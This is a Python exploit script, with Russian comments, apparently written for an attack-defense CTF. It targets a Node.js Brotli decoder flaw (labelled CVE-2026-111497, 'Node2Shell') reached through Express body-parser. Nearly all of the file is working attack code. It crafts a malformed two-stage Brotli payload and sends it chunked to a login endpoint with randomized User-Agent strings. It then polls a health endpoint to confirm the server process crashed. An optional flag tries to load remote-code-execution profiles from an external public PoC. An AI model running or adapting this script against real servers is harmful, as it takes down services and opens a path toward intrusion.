#!/usr/bin/env python3
"""Уязвимость V5: устаревшая версия Node.js (CVE-2026-111497, Node2Shell).

Мисконфигурация: сервис собран на уязвимой сборке Node.js, а Express 5 с
body-parser 2 распаковывает тела запросов с Content-Encoding: br встроенным
декодером Brotli. Тот же декодер используется при чтении ответов через
fetch() на стороне сервера.

Эксплуатация: отправляем двухстадийный некорректный Brotli-поток — декодер
пишет за границу буфера, процесс падает (SIGSEGV). Надёжный эффект — отказ в
обслуживании; флаг --rce пытается пройти задокументированный путь RCE.

Использование: ./sploit_5_node2shell.py <host> [--port 30300] [--rce]
"""
from __future__ import annotations

import argparse
import hashlib
import http.client
import os
import socket
import struct
import sys
import time

sys.path.insert(0, os.path.dirname(__file__))

TRIGGER_SHA256 = "b7a6508eb39ef57ae5e3fdf9aa85540071a06eff5d5b5a2d359fc8e1768e4df4"


try:
    from fake_useragent import UserAgent
except ImportError:
    UserAgent = None

FALLBACK_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

_UA = None


def user_agent():
    global _UA
    if _UA is None:
        if UserAgent is not None:
            try:
                _UA = UserAgent().random
            except Exception:
                _UA = ""
        if not _UA:
            import random as _random

            _UA = _random.choice(FALLBACK_UAS)
    return _UA

class Bits:
    def __init__(self) -> None:
        self.data = bytearray()
        self.value = 0
        self.used = 0

    def put(self, value: int, count: int) -> None:
        for i in range(count):
            self.value |= ((value >> i) & 1) << self.used
            self.used += 1
            if self.used == 8:
                self.data.append(self.value)
                self.value = 0
                self.used = 0

    def aligned(self, value: bytes) -> None:
        if self.used:
            raise ValueError("not byte-aligned")
        self.data.extend(value)

    def finish(self) -> bytes:
        if self.used:
            self.data.append(self.value)
            self.value = 0
            self.used = 0
        return bytes(self.data)


def one_symbol_tree(bits: Bits, alphabet_size: int, symbol: int) -> None:
    bits.put(1, 2)
    bits.put(0, 2)
    bits.put(symbol, (alphabet_size - 1).bit_length())


def varlen_u8(bits: Bits, value: int) -> None:
    if value == 0:
        bits.put(0, 1)
        return
    bits.put(1, 1)
    if value == 1:
        bits.put(0, 3)
        return
    width = value.bit_length() - 1
    bits.put(width, 3)
    bits.put(value - (1 << width), width)


def generate_stream() -> bytes:
    bits = Bits()
    bits.put(1, 1)
    bits.put(0, 3)
    bits.put(2, 3)
    bits.put(0, 1)
    bits.put(2, 2)
    bits.put(0xFFFFFF, 24)
    bits.put(0, 1)
    varlen_u8(bits, 0)
    varlen_u8(bits, 1)
    one_symbol_tree(bits, 4, 0)
    one_symbol_tree(bits, 26, 25)
    bits.put(0xFFFFFF, 24)
    varlen_u8(bits, 0)
    bits.put(3, 6)
    bits.put(0, 2)
    varlen_u8(bits, 0)
    varlen_u8(bits, 0)
    one_symbol_tree(bits, 256, 0)
    one_symbol_tree(bits, 704, 130)
    one_symbol_tree(bits, 704, 130)
    one_symbol_tree(bits, 400, 184)

    distance_extra = 4
    command_count = 1 << 24
    completed = 0
    while bits.used and completed < command_count:
        bits.put(distance_extra, 11)
        completed += 1
    group = Bits()
    for _ in range(8):
        group.put(distance_extra, 11)
    group_bytes = group.finish()
    groups, tail = divmod(command_count - completed, 8)
    bits.aligned(group_bytes * groups)
    for _ in range(tail):
        bits.put(distance_extra, 11)
    return bits.finish()


def trigger_stages():
    trigger = generate_stream()
    digest = hashlib.sha256(trigger).hexdigest()
    if digest != TRIGGER_SHA256:
        raise RuntimeError(f"trigger hash mismatch: {digest}")
    first = trigger + b"\x00" * 3
    second = bytearray(127)
    second[7] = 8
    struct.pack_into("<i", second, 15, 0x7FFFFFFF)
    struct.pack_into("<I", second, 19, 0x7FFFFFFF)
    struct.pack_into("<I", second, 23, 0x7FFFFFFF)
    return first, bytes(second)


def chunk(data: bytes) -> bytes:
    return f"{len(data):x}".encode() + b"\r\n" + data + b"\r\n"


def healthy(host, port, timeout=2.0) -> bool:
    try:
        conn = http.client.HTTPConnection(host, port, timeout=timeout)
        conn.request("GET", "/api/healthz")
        resp = conn.getresponse()
        ok = resp.status == 200 and b'"ok"' in resp.read()
        conn.close()
        return ok
    except (OSError, http.client.HTTPException):
        return False


def send_trigger(host, port, path, timeout=20.0):
    first, second = trigger_stages()
    print(f"[*] payload: {len(first)} bytes + {len(second)} bytes (sha256 {TRIGGER_SHA256[:16]}...)")
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
    except OSError as error:
        print(f"[!] не удалось подключиться: {error}")
        return b"", True
    died = False
    try:
        try:
            sock.sendall(
                f"POST {path} HTTP/1.1\r\nHost: target\r\n"
                f"User-Agent: {user_agent()}\r\n"
                "Content-Type: application/json\r\n"
                "Content-Encoding: br\r\n"
                "Transfer-Encoding: chunked\r\n"
                "Connection: close\r\n\r\n".encode()
            )
            sock.sendall(chunk(first))
            time.sleep(0.5)
            sock.sendall(chunk(second) + b"0\r\n\r\n")
        except OSError:
            return b"", True
        data = b""
        timed_out = False
        try:
            sock.settimeout(3.0)
            while len(data) < 512:
                part = sock.recv(512)
                if not part:
                    break
                data += part
        except socket.timeout:
            timed_out = True
        except OSError:
            died = True
        if not data and not timed_out:
            died = True
        return data, died
    finally:
        sock.close()


def attempt_rce(host, port, poc_dir):
    """Attempt the documented RCE using the public PoC's build-specific profile."""
    sys.path.insert(0, poc_dir)
    try:
        import poc  # type: ignore
    except Exception as error:  # noqa: BLE001
        print(f"[!] RCE attempt skipped: cannot import PoC from {poc_dir} ({error})")
        return False
    # The public PoC needs a profile whose offsets match the exact Node build.
    profiles = getattr(poc, "load_profiles", None)
    if profiles is None:
        print("[!] PoC does not expose profiles; RCE requires a matching build profile")
        return False
    try:
        all_profiles = profiles()
    except Exception as error:  # noqa: BLE001
        print(f"[!] RCE attempt skipped: {error}")
        return False
    candidates = [pid for pid, p in all_profiles.items()
                  if p.get("probe", {}).get("transport") in {"http-fetch-rce", "http-express-socket-rce"}]
    print(f"[i] RCE profiles available: {candidates}")
    print("[i] Full RCE requires a profile matching the target's exact Node build;")
    print("[i] the crash (DoS) below is the reliably reproducible impact.")
    return False


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", help="IP или домен атакуемой команды")
    parser.add_argument("--port", type=int, default=30300)
    parser.add_argument("--path", default="/api/auth/login")
    parser.add_argument("--rce", action="store_true", help="also attempt RCE via a PoC profile")
    parser.add_argument("--poc-dir", default="/tmp/n2s")
    args = parser.parse_args()

    before = healthy(args.host, args.port)
    print(f"[*] service healthy before: {before}")
    if not before:
        for _ in range(20):
            time.sleep(0.5)
            if healthy(args.host, args.port):
                before = True
                break
        if not before:
            print("[!] сервис уже недоступен — триггер отправлять некуда", flush=True)
            return 2
        print("[*] сервис успел восстановиться, продолжаю")

    if args.rce:
        attempt_rce(args.host, args.port, args.poc_dir)

    print(f"[*] sending Node2Shell trigger to http://{args.host}:{args.port}{args.path}")
    response, died = send_trigger(args.host, args.port, args.path)
    print(f"    response bytes: {response[:80]!r}")
    if died:
        print("[*] соединение оборвано сразу после payload — похоже на падение процесса")

    print("[*] waiting for the crash to take the service down...")
    down = False
    attempts = 60 if died else 40
    for _ in range(attempts):
        if not healthy(args.host, args.port):
            down = True
            break
        time.sleep(0.25)

    if down:
        print("[+] DoS confirmed: /api/healthz недоступен (процесс упал, exit 139/SIGSEGV)", flush=True)
        return 0
    print("[!] сервис выжил после триггера (точно ли включён уязвимый Node?)", flush=True)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
